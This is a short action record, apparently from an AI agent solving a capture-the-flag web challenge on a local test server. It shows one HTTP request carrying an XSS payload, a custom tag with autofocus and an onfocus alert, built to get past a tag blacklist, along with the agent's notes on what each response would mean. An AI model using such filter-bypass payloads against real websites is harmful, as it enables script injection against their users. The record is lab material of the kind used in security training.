# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success if response contains flag/success image instead of TypeError; 'Sorry you can't use that tag' means z is also blacklisted; TypeError means payload passed filter but eval path still runs","directly_call_identifier":"z_tag_autofocus_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"FLAG","method":"GET","query-params":"name=\u003cz autofocus onfocus=alert(\"XSS\")\u003e","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32801/page"},"next_movements":[{"id":"explore_session_flow_cookie_signal","op":"done"},{"id":"try_session_then_payload_with_cookie","op":"skip"},{"id":"try_z_custom_tag_autofocus","op":"doing"}]}
```

